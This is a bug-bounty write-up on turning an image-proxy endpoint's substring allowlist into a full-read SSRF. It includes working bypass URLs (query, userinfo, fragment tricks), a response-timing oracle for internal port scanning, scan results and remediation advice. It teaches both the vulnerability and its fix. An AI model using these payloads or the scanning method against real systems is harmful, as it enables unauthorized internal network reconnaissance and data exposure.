# How an Image Proxy Endpoint Turned Into an Internal Port Scanner

- **Source URL:** https://medium.com/@jhack4356/how-an-image-proxy-endpoint-turned-into-an-internal-port-scanner-dadc96ddd6e0
- **Fetched from:** https://medium.com/feed/@jhack4356
- **Fetched:** 2026-12-23
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15057 (id 15057)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
A few days ago I was reverse-engineering a WeChat mini-program for a website-builder platform. My original target was its login session handling. Instead, in a completely unremarkable corner, I found an SSRF that I eventually pushed all the way into the internal network, where I read a real 28,000-byte page from an internal service.

The path was winding, and I overturned two of my own conclusions along the way, so here is the whole thing written down.

***Compliance note.*** *All testing was performed within an authorized scope. I verified reachability and readability only — no data was exfiltrated, no lateral movement was attempted. Client site details and out-of-band domains have been redacted. If you find a similar issue in production, report it through the vendor’s SRC or CNVD rather than publishing details.*

### What SSRF Actually Is

A quick primer for anyone unfamiliar. SSRF stands for Server-Side Request Forgery. The idea is simple: a request that should have originated from your own machine is instead issued by the server on your behalf.

Why does that matter? Because you and the server are not in the same place. You are on the public internet; it is on an internal network. The firewall blocks you, not it.

- It can reach 127.0.0.1; you cannot.
- It can reach MySQL, Redis, and ops consoles running internally; you cannot.
- It can reach 169.254.169.254 (the cloud metadata address) — get a temporary credential there and, with luck, you own the whole machine.
- And the request leaves from *its* IP, so your real address stays hidden.

SSRFs are usually grouped into three tiers by whether you can see the response: **full read** (the internal response body is handed straight back to you), **blind** (you only learn success or failure), and **semi-blind**. This one, unfortunately for the target, was the worst tier: full read.

The root cause fits in one sentence: the request URL is supplied by the user and the server did not handle it properly. Note “did not handle it properly” — not “did not handle it.” This endpoint *did* have an allowlist. The problem was *how* the allowlist was implemented.

### How the Endpoint Surfaced

I unpacked the mini-program’s wxapkg. All business logic lives in a single app-service.js, a bit over one megabyte. The routine first move is to sweep for endpoints:

grep -oE "\[a-zA-Z0-9\_/\]+\.jsp" app-service.js | sort | uniq -c | sort -rn

That dumps a dozen or so jsp paths. wxAppImgTransfer.jsp appears only 3 times — not many — but its parameter name jumps out:

url: c + "/wxAppImgTransfer.jsp?imgUrl=" + h.avatorUrl

imgUrl. Whenever a parameter name contains url, uri, path, or host and the value is an address, I pull it aside for a closer look.

What does it do? Scroll up for context and it is obvious — this is the code that renders a business-card poster:

```
initCanvas: function () {
    var p = (0, t.promisify)(wx.downloadFile);
    p({ url: c + "/wxAppImgTransfer.jsp?imgUrl=" + h.avatorUrl })
     .then(function (a) { /* ... draw onto canvas ... */ })
}
```
A mini-program canvas cannot draw cross-origin images directly, so the flow is: hand the user’s avatar URL to the server, the server downloads it, the mini-program pulls it back with downloadFile, and it gets drawn into the poster.

An extremely common proxy pattern. I did not think much of it at first.

Two more lines in the same file:

```
app-service.js:5316   if (!nv_url) return("http://allow.target.com/image/wxImage/default_img.png");
app-service.js:23174  c.avatorUrl || (c.avatorUrl = "http://allow.target.com/image/wxImage/head.png");
```
The fallback images used when a user has no avatar all point at allow.target.com — the default image CDN for this platform's "light site" product line.

***Key lead.*** *Everything that follows revolves around this domain. A fallback domain hardcoded in the source is almost certainly in the server-side allowlist.*

### First: Confirm It Really Issues Requests

Before thinking about bypasses, one thing has to be established: does this endpoint actually make outbound requests at all? If not, everything downstream is wasted effort.

GET /wxAppImgTransfer.jsp?imgUrl=http://allow.target.com/image/wxImage/default\_img.png HTTP/1.1

Host: target.com

HTTP/1.1 200 OK

Content-Type: image/jpeg; charset=UTF-8

Content-Length: 2204

2204 bytes, a genuine image. Confirmed: the server fetches the picture.

Now try some other domains:

https://www.example.com/favicon.ico                    → 200, 12 bytes

https://cdn.example.net/npm/bootstrap/... → 200, 12 bytes

no imgUrl parameter at all → 200, 12 bytes

Those 12 bytes are not an empty string. A hexdump shows six CRLFs. So there *is* an allowlist, and anything not on it gets a few blank lines back.

At this point it looks like a reasonably well-behaved image proxy with an allowlist.

### My First Conclusion Was Wrong

Next I went after bypasses. I took an out-of-band (OOB) domain I control and probed what the allowlist accepts:

http://other.target.com.\<OOB>/sub1       → 12 bytes, rejected

http://target.com.\<OOB>/sub3 → 12 bytes, rejected

http://allow.target.com.\<OOB>/sub2 → 63 bytes, accepted

The OOB listener received the request:

GET /sub2 HTTP/1.1

User-Agent: Java/1.8.0\_XXX

Host: allow.target.com.\<payload>.oob.example

And those 63 bytes match what my OOB server actually returned, byte for byte — same md5, eb59dad9. Full-read SSRF, confirmed.

The conclusion I wrote at the time: *the allowlist is a prefix match — any hostname starting with allow.target.com is let through.*

Wrong.

Later I froze the OOB domain and varied only the position and spelling of allow.target.com inside the URL, firing off a batch of samples:

http://\<OOB>/allow.target.com          → accepted (in the path)

http://\<OOB>/?a=allow.target.com → accepted (in the query string)

http://\<OOB>/x#allow.target.com → accepted (in the fragment)

http://allow.target.com@\<OOB>/t4 → accepted (in the userinfo)

http://xallow.target.com.\<OOB>/t5 → accepted (an extra x in front)

http://ALLOW.TARGET.COM.\<OOB>/t7 → 12 bytes, rejected

The most revealing raw request my OOB server received:

GET /allow.target.com HTTP/1.1

User-Agent: Java/1.8.0\_XXX

Host: \<payload>.oob.example

The allowlist string sits only in the path. The hostname is, cleanly, my own OOB domain.

Four clues line up:

- It works in the path, query string, fragment, and userinfo — so it is not startsWith, and it is not comparing hosts.
- xallow.target.com passes too, which rules out prefix matching entirely.
- Uppercase is rejected, so the comparison is case-sensitive — consistent with String.contains.
- It passes even without http://, so the check happens *before* URL parsing. What it looks at is just a blob of text.

So the real check is:

`if (imgUrl.contains("allow.target.com")) { allow } else { return 12 blank bytes }`
The problem is not the allowlist. It is how the allowlist was implemented.

The check inspects the raw string for a substring; the actual connection uses the host computed by the URL parser. Two different things, and nobody is responsible for reconciling them. CWE-20 calls this a check/use inconsistency.

Once that clicks, @ and # tricks become unnecessary. The cheapest form is to just stuff the token into a query parameter:

imgUrl=http://127.0.0.X:8082/?v=allow.target.com   → 28171 bytes

imgUrl=http://127.0.0.X:8082/ → 12 bytes, rejected

Same machine, same port. Thirteen extra characters in the query string turn a rejection into the full response body of an internal service.

### Reaching the Public Internet Is Not Enough

So far I have proven the server will fetch from a machine I control. That is not sufficient. What I actually wanted to know: can it probe the internal network?

The difficulty is that internal hosts will never call back to me, so an OOB callback cannot confirm anything. Worse, the DDNS domain I had prepared had not propagated — its NS records were not even visible in public DNS, so the OOB channel was dead for half a day until I switched to Burp Collaborator.

The approach I eventually settled on: first **calibrate** the meaning of the responses using targets whose true state I already know, then use that ruler to measure unknown targets.

***The oracle.***

True state of target | HTTP | Time | Body | Meaning

Not on allowlist (no connection) | 200 | \~0.25s | 12 B | six CRLFs; no packet sent

Open + HTTP 2xx | 200 |

I picked targets with known real states and recorded what the endpoint returned — status code, elapsed time, body size, md5:

- Off-allowlist, e.g. example.com → 200, 12 bytes, \~0.25s. No connection was ever made.
- Port open, valid HTTP → 200, response body is the peer’s content, echoed verbatim.
- Port open but not HTTP, e.g. port 25 SMTP → 500, 3083-byte error page, \~0.6s. The handshake succeeded; it just could not be parsed.
- Port closed, RST → 500, 3083 bytes, \~0.2s.
- Peer silently drops → hangs until timeout.

The critical point: **12 bytes and 3083 bytes are two entirely different code paths.** Twelve bytes means the allowlist rejected it and the server sent no packet at all. Thirty-odd hundred bytes means the allowlist passed, a TCP connection genuinely succeeded, and only the image extraction failed.

With that distinction, “did a connection happen?” becomes an observable quantity.

### Proving It Really Connected to 127.0.0.X

Uniformly using http://allow.target.com@\<HOST>:9/ (port 9 is closed almost everywhere), I checked how each range responded:

127.0.0.1:9     500  0.270s  3083 B

127.0.0.X:9 500 0.234s 3083 B ← target

127.0.0.X:9 500 0.157s 3083 B

192.168.X.X:9 500 0.220s 3083 B

172.16.X.X:9 500 0.192s 3083 B

10.0.0.X:9 timeout >8s 0

----

control: www.example.com:9 200 0.251s 12 B

127.0.0.X behaves exactly like the server's own loopback 127.0.0.1, and nothing like the allowlist-rejected example.com. That establishes it really did send a TCP SYN to 127.0.0.X.

A side observation: 10.0.0.0/8 drops packets (hangs to timeout) while 127, 192.168, and 172.16 return RST (instant failure). The network policies of different ranges were distinguishable one by one — which, by itself, already constitutes internal network reconnaissance.

### 44 Ports, Only 8082 Open

I scanned 44 common ports on both 127.0.0.1 and 127.0.0.X: 80, 443, 8080, 8000, 8082, 9000, 7001, 3306, 6379, 11211, 27017, 9200, 2375, 5432, 22, 445, and others.

Forty-three returned the 3083-byte error page. Only 8082 responded:

127.0.0.1:8082   200  0.262s  28171 B  image/jpeg  md5=683248fd

127.0.0.X:8082 200 0.254s 28171 B image/jpeg md5=683248fd

### What I Read

Saved to disk, it turned out to be the complete homepage of an actual, in-use customer site (redacted):

\<title>Customer Mall — Customer Technology Co., Ltd.\</title>

\<meta property="og:url" content="http://www.customer-site.example/">

The page contained ICP-filing lookup links, Alipay, Tenpay, 10086 — a dozen outbound domains. Confirmed: this is the internal HTTP service that renders hosted sites, not a placeholder page and not an error page.

The Service-Lane response header began with REDACTED-NODE, matching the same backend node I had seen when capturing the login endpoint at the very start.

I then tried port 8082 across 127.0.0.1 through 127.0.0.X, plus 127.X.X.X and localhost. Twenty-eight of thirty-three responded, with identical response size and md5. The ones that failed were purely because I ran out of retries — 127.0.0.0/8 is entirely loopback, so there is no such thing as one address being individually closed.

### Overturning My Second Conclusion

Midway through I had also guessed something: when /robots.txt returned nothing, I assumed the path did not exist, the response was non-2xx, and Java's HttpURLConnection threw a FileNotFoundException.

Then I ran a control against an allowlisted host:

http://allow.target.com/aaaaaaaaaaaa                  → 200, 162 bytes

http://allow.target.com/image/wxImage/default\_img.png → 200, 2204 bytes

Those 162 bytes were nginx’s 404 page, echoed verbatim:

\<center>\<h1>404 Not Found\</h1>\</center>\<hr>\<center>nginx\</center>

So the client writes the response body back regardless of the status code the peer returns. My FileNotFoundException theory does not hold. Discarded.

That finding actually strengthens the case, though: internal 404 pages, redirect pages, and login-failure pages are all readable, and can be used to fingerprint what an internal service is and what state it is in.

### Impact

What an attacker can do:

With no credentials at all, a single GET is enough to determine whether an internal port is open, closed, or filtered by a firewall. And the attacker needs no outbound channel of their own — the echo *is* the channel.

Read the full response of an internal HTTP service — here, 28,171 bytes of real content from 127.0.0.X:8082.

The site read belongs to a different entity than the mini-program tenant under test, so cross-tenant content disclosure is a genuine risk.

It also leaked User-Agent: Java/1.8.0\_XXX and several egress IPs.

What I did *not* do, for the record:

169.254.169.254 was tried; it failed after 3.2 seconds, so no cloud metadata was obtained.

I did not scan 10.0.0.0/8 broadly — that range drops packets and each attempt costs an 8+ second timeout, too expensive.

I did not attempt gopher or dict exploitation against internal Redis or Memcached.

I did not path-traverse the service on 8082 — once readability was confirmed, I stopped.

There *is* a WAF: file:// and netdoc:// get a 403. But it only filters protocols, and it cannot see the allowlist logic flaw.

One honest caveat: the hit rate decays. Early on roughly half of my requests landed; under sustained load it dropped to about one in ten — likely multiple backend nodes plus rate limiting and circuit breaking. This does not affect the conclusion, because a single 28,171-byte response is enough to prove the chain works.

### How to Fix It

Four things are enough.

**First, parse before comparing.** Call new URL(imgUrl).getHost() and then do an exact match or a strict suffix match against the allowlist. Never run contains or startsWith against the raw imgUrl.

**Second, constrain the URL shape.** Allow only http and https; reject @ and #.

**Third, re-validate the IP after resolution.** Block RFC1918, 127.0.0.0/8, 169.254.0.0/16, and IPv6 link-local ranges. Pin the same IP between resolution and connection to defeat DNS rebinding.

**Fourth, stop echoing.** Do not hand back the peer’s response body verbatim. Emit only validated image content with a fixed Content-Type. While you are at it: add outbound timeouts and rate limiting, and stop putting the version number in the User-Agent.

It all comes down to one line: **the thing you validate has to be the same thing you actually use.** The allowlist looks at a string; the connection looks at a host; that gap in between *is* the vulnerability.

### Wrapping Up

Twice in this engagement I retracted a conclusion — once “prefix matching,” once the FileNotFoundException theory. Neither changes whether the vulnerability is real, but leave a wrong inference in a report and the credibility of everything else goes with it.

And the old saw holds: *no visible echo does not mean no vulnerability.* In my first draft I wrote this up as “unsuccessful,” solely because I was getting 12 blank bytes back and could see nothing. Only when the OOB channel came online did I discover how wrong that was.

***A reusable method.*** *To prove internal-probing capability with a blind SSRF, the order is: build an oracle (calibrate response semantics against known truths) → classify network ranges (RST vs DROP) → scan ports → retrieve real content. Just observing that “all responses look the same” will never prove anything.*
